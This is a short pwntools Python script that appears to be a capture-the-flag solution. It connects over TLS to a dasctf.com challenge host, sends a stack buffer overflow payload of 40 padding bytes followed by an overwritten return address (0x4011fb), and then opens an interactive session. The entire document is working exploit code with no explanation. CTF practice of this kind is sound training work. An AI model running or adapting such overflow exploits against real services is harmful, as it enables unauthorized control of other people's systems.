from pwn import*
p=remote("0b1a0d20615b23cf56efdd7c.tcp-ctf2.dasctf.com", 9999, ssl=True, sni="0b1a0d20615b23cf56efdd7c.tcp-ctf2.dasctf.com")
payload=b'A'*40+p64(0x4011fb)
p.sendline(payload)
p.interactive()
